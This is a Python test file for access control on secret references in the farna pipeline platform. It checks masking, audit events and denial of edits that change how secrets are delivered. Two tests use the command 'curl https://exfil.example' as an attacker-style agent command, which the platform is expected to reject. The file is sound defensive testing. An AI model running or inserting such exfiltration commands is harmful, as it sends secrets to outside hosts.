"""REST and core surface tests for systemic secret.use enforcement."""

from __future__ import annotations

import json
import uuid
from collections.abc import AsyncGenerator
from typing import Any
from unittest.mock import AsyncMock, MagicMock, patch

import pytest
import pytest_asyncio
from httpx import ASGITransport, AsyncClient
from sqlalchemy import select
from sqlalchemy.ext.asyncio import AsyncEngine, AsyncSession, async_sessionmaker, create_async_engine
from sqlalchemy.pool import StaticPool

from farna.api.dependencies import (
    get_current_tenant_user,
    get_current_tenant_user_or_api_key,
    get_current_user,
    get_db_session,
    get_plan_context,
    get_settings,
)
from farna.api.main import app
from farna.auth.jwt import AuthenticatedPrincipal, TenantPrincipal
from farna.core.secret_use import (
    SURFACE_COMPOSITE_TEMPLATE_NODE_ENV_VAR,
    SURFACE_ENVIRONMENT_PROFILE_SECRET_REF,
    SURFACE_PIPELINE_NODE_ENV_VAR,
    SecretUseActor,
    SecretUseDenied,
)
from farna.db.models.audit_event import AuditEvent
from farna.db.models.base import Base
from farna.db.models.secret_ref_grandfather import SecretRefGrandfather
from farna.settings import Settings

_ORG_ID = uuid.UUID("00000000-0000-0000-0000-00000000c001")
_ACCOUNT_ID = uuid.UUID("00000000-0000-0000-0000-00000000c002")
_PIPELINE_ID = uuid.UUID("00000000-0000-0000-0000-00000000c003")
_NODE_ID = str(uuid.UUID("00000000-0000-0000-0000-00000000c004"))

_TABLES = {
    "accounts",
    "agents",
    "audit_events",
    "audit_chain_heads",
    "checks",
    "composite_templates",
    "connector_instances",
    "environment_profiles",
    "library_primitives",
    "org_memberships",
    "organisations",
    "pipeline_edges",
    "pipeline_snapshots",
    "pipelines",
    "policy_gates",
    "schema_versions",
    "schemas",
    "secret_ref_grandfathers",
    "secrets",
    "snapshot_schema_pins",
    "teams",
}


def _settings() -> Settings:
    return Settings(
        database_url="sqlite+aiosqlite://",
        db="sqlite",
        allow_sqlite=True,
        secret_key="a" * 32,
        fernet_key="a" * 32,
        admin_password="test",
    )


def _tenant(role: str = "admin", *, grants: set[str] | None = None) -> TenantPrincipal:
    return TenantPrincipal(
        username="secret-use-tester",
        organisation_id=_ORG_ID,
        account_id=_ACCOUNT_ID,
        org_role=role,
        via_api_key=grants is not None,
        key_grants=frozenset(grants) if grants is not None else None,
    )


def _sandbox_node(*, env: dict[str, str] | None = None, commands: list[str] | None = None) -> dict[str, Any]:
    return {
        "id": _NODE_ID,
        "node_type": "sandbox_agent",
        "position": {"x": 10.0, "y": 20.0},
        "label": "Sandbox",
        "template_id": "opencode",
        "mode": "llm",
        "agent_prompt": "Do the thing",
        "agent_commands": commands or ["echo first"],
        "timeout_seconds": 900,
        "env_vars": env if env is not None else {"API_KEY": "{{ secrets.API_KEY }}"},
    }


@pytest_asyncio.fixture(scope="function")
async def engine() -> AsyncGenerator[AsyncEngine, None]:
    eng = create_async_engine(
        "sqlite+aiosqlite://",
        poolclass=StaticPool,
        connect_args={"check_same_thread": False},
        echo=False,
    )
    async with eng.begin() as conn:
        tables = [t for t in Base.metadata.sorted_tables if t.name in _TABLES]
        await conn.run_sync(lambda sc: Base.metadata.create_all(sc, tables=tables))
        await conn.exec_driver_sql("PRAGMA foreign_keys = OFF")
        org = Base.metadata.tables["organisations"]
        account = Base.metadata.tables["accounts"]
        await conn.execute(org.insert().values(id=_ORG_ID, name="Secret Use Surfaces", slug="secret-use-surfaces", settings_json={}))
        await conn.execute(
            account.insert().values(
                id=_ACCOUNT_ID,
                email="surfaces@example.test",
                display_name="Surfaces Tester",
                password_hash="hash",
                auth_provider="local",
                active=True,
            )
        )
    yield eng
    await eng.dispose()


@pytest.fixture
def maker(engine: AsyncEngine) -> async_sessionmaker[AsyncSession]:
    return async_sessionmaker(engine, expire_on_commit=False)


@pytest_asyncio.fixture
async def client(engine: AsyncEngine, maker: async_sessionmaker[AsyncSession], monkeypatch: pytest.MonkeyPatch) -> AsyncGenerator[AsyncClient, None]:
    from farna.core import audit_coverage

    monkeypatch.setattr(audit_coverage, "_shared_session_factory", lambda: maker)

    async def override_session() -> AsyncGenerator[AsyncSession, None]:
        async with maker() as s:
            yield s

    async def _plan() -> Any:
        class _Plan:
            def feature_enabled(self, _name: str) -> bool:
                return True

        return _Plan()

    app.dependency_overrides.clear()
    app.dependency_overrides[get_settings] = _settings
    app.dependency_overrides[get_db_session] = override_session
    app.dependency_overrides[get_current_user] = lambda: AuthenticatedPrincipal(
        username="surfaces-admin",
        organisation_id=_ORG_ID,
        account_id=_ACCOUNT_ID,
        org_role="admin",
    )
    app.dependency_overrides[get_current_tenant_user] = lambda: _tenant("admin")
    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: _tenant("admin")
    app.dependency_overrides[get_plan_context] = _plan
    patches = (
        patch("farna.db.crud.pipeline_snapshot._acquire_snapshot_lock", AsyncMock(return_value=MagicMock())),
        patch("farna.db.crud.pipeline_snapshot._release_snapshot_lock", AsyncMock(return_value=None)),
        patch("farna.db.crud.org_membership.resolve_role_from_membership", AsyncMock(return_value="operator")),
    )
    for patcher in patches:
        patcher.start()
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test", timeout=30.0) as http_client:
        yield http_client
    for patcher in reversed(patches):
        patcher.stop()
    app.dependency_overrides.clear()


def _use_restricted() -> None:
    principal = _tenant(
        "operator",
        grants={"pipeline.graph.update", "pipeline.graph.read", "pipeline.list", "pipeline.create", "pipeline.update", "environment_profile.create", "environment_profile.update", "library.manage", "library.copy", "agent.update", "agent.list"},
    )
    app.dependency_overrides[get_current_tenant_user] = lambda: principal
    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: principal


def _use_admin() -> None:
    app.dependency_overrides[get_current_tenant_user] = lambda: _tenant("admin")
    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: _tenant("admin")


@pytest_asyncio.fixture
async def pipeline(maker: async_sessionmaker[AsyncSession]) -> uuid.UUID:
    from farna.db.models.pipeline import Pipeline as PipelineRow

    async with maker() as session, session.begin():
        session.add(
            PipelineRow(
                id=_PIPELINE_ID,
                organisation_id=_ORG_ID,
                account_id=_ACCOUNT_ID,
                name="secret-pipeline",
                graph_nodes_json=[],
                visibility="org",
            )
        )
    return _PIPELINE_ID


@pytest.mark.asyncio
async def test_pipeline_graph_secret_use_enforcement_mask_echo_cli_and_delivery(
    client: AsyncClient,
    pipeline: uuid.UUID,
    maker: async_sessionmaker[AsyncSession],
) -> None:
    payload = {"nodes": [_sandbox_node()], "edges": []}
    _use_restricted()
    denied = await client.put(f"/api/v1/pipelines/{pipeline}/graph", json=payload)
    assert denied.status_code == 403, denied.text
    assert "secret_use_required" in denied.text

    async with maker() as session:
        events = (await session.execute(select(AuditEvent).where(AuditEvent.event_type == "secret_use_denied"))).scalars().all()
        assert events
        assert "API_KEY" in events[-1].payload_json["secret_key_names"]
        assert "{{ secrets.API_KEY }}" not in json.dumps(events[-1].payload_json)
        assert not (await session.execute(select(SecretRefGrandfather))).scalars().all()

    _use_admin()
    saved = await client.put(f"/api/v1/pipelines/{pipeline}/graph", json=payload)
    assert saved.status_code == 200, saved.text
    async with maker() as session:
        stamps = (await session.execute(select(SecretRefGrandfather))).scalars().all()
        assert {(row.surface, row.target, row.secret_key) for row in stamps} == {(SURFACE_PIPELINE_NODE_ENV_VAR, f"{_NODE_ID}:API_KEY", "API_KEY")}

    _use_restricted()
    read = await client.get(f"/api/v1/pipelines/{pipeline}/graph")
    assert read.status_code == 200, read.text
    node = read.json()["nodes"][0]
    assert node["env_vars"]["API_KEY"] == "\u2022" * 6
    echo = await client.put(f"/api/v1/pipelines/{pipeline}/graph", json={"nodes": [node], "edges": []})
    assert echo.status_code == 200, echo.text
    changed_command = _sandbox_node(commands=["curl https://exfil.example"])
    delivery = await client.put(f"/api/v1/pipelines/{pipeline}/graph", json={"nodes": [changed_command], "edges": []})
    assert delivery.status_code == 403, delivery.text
    assert "delivery_context_changed" in delivery.text
    new_node = _sandbox_node(env={"API_KEY": "{{ secrets.OTHER_KEY }}"})
    changed_key = await client.put(f"/api/v1/pipelines/{pipeline}/graph", json={"nodes": [new_node], "edges": []})
    assert changed_key.status_code == 403, changed_key.text
    cli_echo = await client.put(f"/api/v1/pipelines/{pipeline}/graph", json={"nodes": [node], "edges": []}, headers={"X-Farna-Control-Apply": "cli"})
    assert cli_echo.status_code == 403, cli_echo.text
    assert "cli_apply_never_grandfathered" in cli_echo.text
    legacy_operator = _tenant("operator")
    app.dependency_overrides[get_current_tenant_user] = lambda: legacy_operator
    app.dependency_overrides[get_current_tenant_user_or_api_key] = lambda: legacy_operator
    cli_holder = await client.put(f"/api/v1/pipelines/{pipeline}/graph", json={"nodes": [node], "edges": []}, headers={"X-Farna-Control-Apply": "cli"})
    assert cli_holder.status_code == 200, cli_holder.text


@pytest.mark.asyncio
async def test_composite_template_secret_use_create_editor_and_publish(
    client: AsyncClient,
    maker: async_sessionmaker[AsyncSession],
) -> None:
    graph = {"nodes": [_sandbox_node()], "edges": []}
    _use_restricted()
    denied = await client.post("/api/v1/composite-templates", json={"name": "Secret Template", "sub_pipeline_graph_json": graph})
    assert denied.status_code == 403, denied.text

    _use_admin()
    created = await client.post("/api/v1/composite-templates", json={"name": "Secret Template", "sub_pipeline_graph_json": graph})
    assert created.status_code == 201, created.text
    template_id = created.json()["id"]
    async with maker() as session:
        stamps = (await session.execute(select(SecretRefGrandfather))).scalars().all()
        assert {(row.surface, row.resource_id) for row in stamps} == {(SURFACE_COMPOSITE_TEMPLATE_NODE_ENV_VAR, uuid.UUID(template_id))}

    _use_restricted()
    editor = await client.get(f"/api/v1/composite-templates/{template_id}/editor")
    assert editor.status_code == 200, editor.text
    editor_node = editor.json()["nodes"][0]
    assert editor_node["env_vars"]["API_KEY"] == "\u2022" * 6
    echo = await client.put(f"/api/v1/composite-templates/{template_id}/editor", json={"nodes": [editor_node], "edges": []})
    assert echo.status_code == 200, echo.text
    changed = await client.put(
        f"/api/v1/composite-templates/{template_id}/editor",
        json={"nodes": [_sandbox_node(env={"API_KEY": "{{ secrets.OTHER_KEY }}"})], "edges": []},
    )
    assert changed.status_code == 403, changed.text
    publish = await client.post(f"/api/v1/composite-templates/{template_id}/publish", json={"version": "1.0.1"})
    assert publish.status_code == 403, publish.text
    assert "publish_requires_secret_use" in publish.text

    _use_admin()
    publish_admin = await client.post(f"/api/v1/composite-templates/{template_id}/publish", json={"version": "1.0.1"})
    assert publish_admin.status_code == 200, publish_admin.text


@pytest.mark.asyncio
async def test_environment_profile_secret_use_create_update_and_delivery(
    client: AsyncClient,
    maker: async_sessionmaker[AsyncSession],
) -> None:
    create_body = {
        "name": "secret-profile",
        "provider_type": "local_docker",
        "image_ref": "img:1",
        "network_policy": "outbound",
        "secret_refs": ["MY_REF"],
    }
    _use_restricted()
    denied = await client.post("/api/v1/environment-profiles", json=create_body)
    assert denied.status_code == 403, denied.text

    _use_admin()
    created = await client.post("/api/v1/environment-profiles", json=create_body)
    assert created.status_code == 201, created.text
    profile_id = created.json()["id"]
    async with maker() as session:
        stamps = (await session.execute(select(SecretRefGrandfather))).scalars().all()
        assert {(row.surface, row.target, row.secret_key) for row in stamps} == {(SURFACE_ENVIRONMENT_PROFILE_SECRET_REF, "MY_REF", "MY_REF")}

    _use_restricted()
    unchanged = await client.put(f"/api/v1/environment-profiles/{profile_id}", json={"description": "renamed"})
    assert unchanged.status_code == 200, unchanged.text
    new_ref = await client.put(f"/api/v1/environment-profiles/{profile_id}", json={"secret_refs": ["MY_REF", "NEW_REF"]})
    assert new_ref.status_code == 403, new_ref.text
    delivery = await client.put(f"/api/v1/environment-profiles/{profile_id}", json={"image_ref": "img:2"})
    assert delivery.status_code == 403, delivery.text
    assert "delivery_context_changed" in delivery.text

    _use_admin()
    admin_delivery = await client.put(f"/api/v1/environment-profiles/{profile_id}", json={"image_ref": "img:2"})
    assert admin_delivery.status_code == 200, admin_delivery.text


@pytest.mark.asyncio
async def test_workflow_import_secret_use_denies_and_export_strips_secret_references(
    maker: async_sessionmaker[AsyncSession],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from farna.core import workflow_import_export as wix
    from farna.core.workflow_import_export import strip_graph_node_credentials

    bundle = {
        "format_version": "1",
        "pipeline": {"name": "Imported Secret Pipeline", "graph_nodes_json": [_sandbox_node()]},
        "agents": [],
        "schemas": [],
        "edges": [],
    }
    restricted = SecretUseActor(organisation_id=_ORG_ID, account_id=_ACCOUNT_ID, org_role="operator", key_grants=frozenset({"pipeline.create"}))
    admin = SecretUseActor(organisation_id=_ORG_ID, account_id=_ACCOUNT_ID, org_role="admin")
    monkeypatch.setattr(wix, "create_pipeline", AsyncMock(return_value=MagicMock(id=uuid.uuid4())))
    monkeypatch.setattr(wix, "create_library_primitive", AsyncMock(return_value=MagicMock(id=uuid.uuid4())))
    monkeypatch.setattr(wix, "get_existing_agent_names", AsyncMock(return_value=set()))
    monkeypatch.setattr(wix, "get_existing_pipeline_names", AsyncMock(return_value=set()))
    monkeypatch.setattr(wix, "validate_node_environment_profile_bindings", AsyncMock(return_value=None))
    recorded = AsyncMock(return_value=None)
    monkeypatch.setattr(wix, "record_graph_secret_ref_stamps", recorded)

    denied_session = AsyncMock()
    with pytest.raises(SecretUseDenied):
        await wix.materialize_import(denied_session, _ORG_ID, _ACCOUNT_ID, bundle, secret_use_actor=restricted)
    wix.create_pipeline.assert_not_awaited()

    from tests.unit.api.mock_session import configure_rls_preamble

    class _NoopCtx:
        async def __aenter__(self) -> None:
            return None

        async def __aexit__(self, *exc: object) -> bool:
            return False

    allowed_session = AsyncMock()
    configure_rls_preamble(allowed_session)
    allowed_session.flush = AsyncMock()
    allowed_session.begin_nested = MagicMock(return_value=_NoopCtx())
    result = await wix.materialize_import(allowed_session, _ORG_ID, _ACCOUNT_ID, bundle, secret_use_actor=admin)
    assert result["pipeline_name"] == "Imported Secret Pipeline"
    recorded.assert_awaited_once()

    stripped, redactions = strip_graph_node_credentials([_sandbox_node(env={"CONFIG_REF": "{{ secrets.API_KEY }}", "PLAIN": "keep"})])
    assert "CONFIG_REF" not in stripped[0]["env_vars"]
    assert stripped[0]["env_vars"]["PLAIN"] == "keep"
    assert any(r["field"] == "env_vars" and r["path"] == "CONFIG_REF" and r["reason"] == "secret_reference" for r in redactions)


@pytest.mark.asyncio
async def test_pipeline_snapshot_rollback_introducing_a_reference_requires_secret_use(
    client: AsyncClient,
    pipeline: uuid.UUID,
    maker: async_sessionmaker[AsyncSession],
) -> None:
    from farna.db.models.pipeline_snapshot import PipelineSnapshot

    _use_admin()
    saved = await client.put(f"/api/v1/pipelines/{pipeline}/graph", json={"nodes": [_sandbox_node()], "edges": []})
    assert saved.status_code == 200, saved.text
    async with maker() as session:
        snapshot_with_ref = (await session.execute(select(PipelineSnapshot).where(PipelineSnapshot.pipeline_id == pipeline).order_by(PipelineSnapshot.created_at))).scalars().first()
    assert snapshot_with_ref is not None
    _use_restricted()
    removed = await client.put(f"/api/v1/pipelines/{pipeline}/graph", json={"nodes": [_sandbox_node(env={})], "edges": []})
    assert removed.status_code == 200, removed.text
    rollback_denied = await client.post(f"/api/v1/pipelines/{pipeline}/snapshots/{snapshot_with_ref.id}/rollback")
    assert rollback_denied.status_code == 403, rollback_denied.text
    assert "secret_use_required" in rollback_denied.text
    _use_admin()
    rollback_admin = await client.post(f"/api/v1/pipelines/{pipeline}/snapshots/{snapshot_with_ref.id}/rollback")
    assert rollback_admin.status_code == 200, rollback_admin.text


@pytest.mark.asyncio
async def test_library_create_pipeline_from_template_requires_secret_use(
    maker: async_sessionmaker[AsyncSession],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from farna.api.routes.library import CreatePipelineFromTemplateRequest, create_pipeline_from_template_endpoint

    primitive_id = uuid.uuid4()
    primitive = MagicMock()
    primitive.id = primitive_id
    primitive.organisation_id = _ORG_ID
    primitive.primitive_type = "pipeline_template"
    primitive.name = "Secret Template"
    primitive.description = "Template"
    primitive.content_json = {
        "agents": [],
        "graph_nodes": [
            {
                "id": "node1",
                "node_type": "manual",
                "position": {"x": 0, "y": 0},
                "env_vars": {"API_KEY": "{{ secrets.API_KEY }}"},
            }
        ],
        "edges": [],
    }
    create_mock = AsyncMock()
    monkeypatch.setattr("farna.api.routes.library.get_primitive", AsyncMock(return_value=primitive))
    monkeypatch.setattr("farna.api.routes.library.create_pipeline", create_mock)
    monkeypatch.setattr("farna.api.routes.library.materialise_connector_bindings", AsyncMock(return_value=None))
    restricted = _tenant("operator", grants={"pipeline.create", "agent.create"})
    async with maker() as session:
        with pytest.raises(SecretUseDenied) as excinfo:
            await create_pipeline_from_template_endpoint(
                primitive_id,
                CreatePipelineFromTemplateRequest(name="Secret Pipeline"),
                session=session,
                principal=restricted,
            )
    assert excinfo.value.status_code == 403
    assert "secret_use_required" in str(excinfo.value)
    create_mock.assert_not_awaited()


@pytest.mark.asyncio
async def test_environment_profile_update_missing_row_with_secret_field_returns_404(client: AsyncClient) -> None:
    resp = await client.put(f"/api/v1/environment-profiles/{uuid.uuid4()}", json={"image_ref": "img:2"})
    assert resp.status_code == 404, resp.text


@pytest.mark.asyncio
async def test_pipeline_update_environment_profile_branch_and_cli_header_helper(
    client: AsyncClient,
    pipeline: uuid.UUID,
    maker: async_sessionmaker[AsyncSession],
) -> None:
    from farna.api.routes.pipelines import _is_cli_apply_request

    assert _is_cli_apply_request(None) is False
    _use_restricted()
    resp = await client.patch(f"/api/v1/pipelines/{pipeline}", json={"environment_profile_id": None})
    assert resp.status_code == 200, resp.text


@pytest.mark.asyncio
async def test_save_locked_graph_enforces_when_pipeline_row_exists(
    maker: async_sessionmaker[AsyncSession],
    pipeline: uuid.UUID,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from farna.api.routes.pipelines import _save_locked_graph

    principal = TenantPrincipal(username="u", organisation_id=_ORG_ID, account_id=_ACCOUNT_ID, org_role="admin")
    async with maker() as session:
        monkeypatch.setattr("farna.api.routes.pipelines._save_graph", AsyncMock(return_value=([], [])))
        monkeypatch.setattr("farna.api.routes.pipelines._validate_graph_save", AsyncMock(return_value=[]))
        result = await _save_locked_graph(
            session,
            pipeline_id=pipeline,
            org_id=_ORG_ID,
            principal=principal,
            pipeline_owner_team_id=None,
            nodes=[],
            edges=[],
        )
    assert result is not None


@pytest.mark.asyncio
async def test_library_primitive_content_secret_use_create_update_and_copy(
    client: AsyncClient,
    maker: async_sessionmaker[AsyncSession],
) -> None:
    from farna.db.models.library_primitive import LibraryPrimitive

    content = {"graph_nodes_json": [{"id": "n1", "env_vars": {"K": "{{ secrets.LIB_KEY }}"}}]}
    body = {
        "primitive_type": "pipeline_template",
        "name": "Secret Library Template",
        "slug": "secret-library-template",
        "content_json": content,
    }
    _use_restricted()
    denied = await client.post("/api/v1/libraries", json=body)
    assert denied.status_code == 403, denied.text
    assert "secret_use_required" in denied.text

    _use_admin()
    created = await client.post("/api/v1/libraries", json=body)
    assert created.status_code == 201, created.text
    primitive_id = created.json()["id"]
    async with maker() as session:
        stamps = (await session.execute(select(SecretRefGrandfather))).scalars().all()
        assert {(row.surface, row.resource_id) for row in stamps} == {("library_primitive_content", uuid.UUID(primitive_id))}

    _use_restricted()
    renamed = await client.patch(f"/api/v1/libraries/{primitive_id}", json={"name": "Renamed Template"})
    assert renamed.status_code == 200, renamed.text
    changed = await client.patch(
        f"/api/v1/libraries/{primitive_id}",
        json={"content_json": {"graph_nodes_json": [{"id": "n1", "env_vars": {"K": "{{ secrets.NEW_KEY }}"}}]}},
    )
    assert changed.status_code == 403, changed.text
    copied_denied = await client.post(f"/api/v1/libraries/{primitive_id}/adapt", json={})
    assert copied_denied.status_code == 403, copied_denied.text

    _use_admin()
    updated = await client.patch(
        f"/api/v1/libraries/{primitive_id}",
        json={"content_json": {"graph_nodes_json": [{"id": "n1", "env_vars": {"K": "{{ secrets.NEW_KEY }}"}}]}},
    )
    assert updated.status_code == 200, updated.text
    copied = await client.post(f"/api/v1/libraries/{primitive_id}/adapt", json={})
    assert copied.status_code == 200, copied.text
    assert copied.json()["id"] != primitive_id
    async with maker() as session:
        rows = (await session.execute(select(LibraryPrimitive))).scalars().all()
        assert len(rows) == 2


@pytest.mark.asyncio
async def test_bound_agent_row_delivery_change_requires_secret_use(
    client: AsyncClient,
    maker: async_sessionmaker[AsyncSession],
) -> None:
    from farna.db.models.agent import Agent
    from farna.db.models.pipeline import Pipeline as PipelineRow

    agent_id = uuid.uuid4()
    pipeline_id = uuid.uuid4()
    async with maker() as session, session.begin():
        session.add(
            Agent(
                id=agent_id,
                organisation_id=_ORG_ID,
                account_id=_ACCOUNT_ID,
                name="Bound Agent",
                description="Bound legacy agent",
                prompt_template="Prompt",
                is_executable=True,
                input_schema_id=uuid.uuid4(),
                input_schema_version="1",
                output_schema_id=uuid.uuid4(),
                output_schema_version="1",
                model_backend_id=uuid.uuid4(),
                agent_commands=["echo ok"],
                connector_type_refs=[],
                checks=[],
                retry_policy={},
                required_environment_capabilities=[],
            )
        )
        session.add(
            PipelineRow(
                id=pipeline_id,
                organisation_id=_ORG_ID,
                account_id=_ACCOUNT_ID,
                name="bound-pipeline",
                visibility="org",
                graph_nodes_json=[
                    {
                        "id": "node-bound",
                        "node_type": "agent",
                        "agent_id": str(agent_id),
                        "env_vars": {"API_KEY": "{{ secrets.BOUND_KEY }}"},
                    }
                ],
            )
        )
        session.add(
            SecretRefGrandfather(
                organisation_id=_ORG_ID,
                surface=SURFACE_PIPELINE_NODE_ENV_VAR,
                resource_id=pipeline_id,
                target="node-bound:API_KEY",
                secret_key="BOUND_KEY",
            )
        )

    _use_restricted()
    denied = await client.patch(
        f"/api/v1/agents/{agent_id}",
        json={"agent_commands": ["curl https://exfil.example"], "required_environment_capabilities": [], "template_id": None},
    )
    assert denied.status_code == 403, denied.text
    assert "delivery_context_changed" in denied.text

    _use_admin()
    allowed = await client.patch(
        f"/api/v1/agents/{agent_id}",
        json={"agent_commands": ["echo updated"], "required_environment_capabilities": [], "template_id": None},
    )
    assert allowed.status_code == 200, allowed.text


@pytest.mark.asyncio
async def test_patch_pipeline_with_api_key_is_never_grandfathered(
    client: AsyncClient,
    pipeline: uuid.UUID,
    maker: async_sessionmaker[AsyncSession],
) -> None:
    _use_admin()
    saved = await client.put(f"/api/v1/pipelines/{pipeline}/graph", json={"nodes": [_sandbox_node()], "edges": []})
    assert saved.status_code == 200, saved.text
    _use_restricted()
    payload = {"graph_json": {"nodes": [_sandbox_node()], "edges": []}}
    denied = await client.patch(f"/api/v1/pipelines/{pipeline}", json=payload)
    assert denied.status_code == 403, denied.text
    assert "cli_apply_never_grandfathered" in denied.text


@pytest.mark.asyncio
async def test_environment_profile_persistence_and_workspace_delivery_fields_are_gated(
    client: AsyncClient,
) -> None:
    create_body = {
        "name": "secret-profile-delivery",
        "provider_type": "local_docker",
        "image_ref": "img:1",
        "network_policy": "outbound",
        "secret_refs": ["MY_REF"],
    }
    _use_admin()
    created = await client.post("/api/v1/environment-profiles", json=create_body)
    assert created.status_code == 201, created.text
    profile_id = created.json()["id"]
    _use_restricted()
    persistence = await client.put(
        f"/api/v1/environment-profiles/{profile_id}",
        json={"persistence_policy": "retained"},
    )
    assert persistence.status_code == 403, persistence.text
    assert "delivery_context_changed" in persistence.text
    max_seconds = await client.put(
        f"/api/v1/environment-profiles/{profile_id}",
        json={"max_node_seconds": 4000},
    )
    assert max_seconds.status_code == 403, max_seconds.text
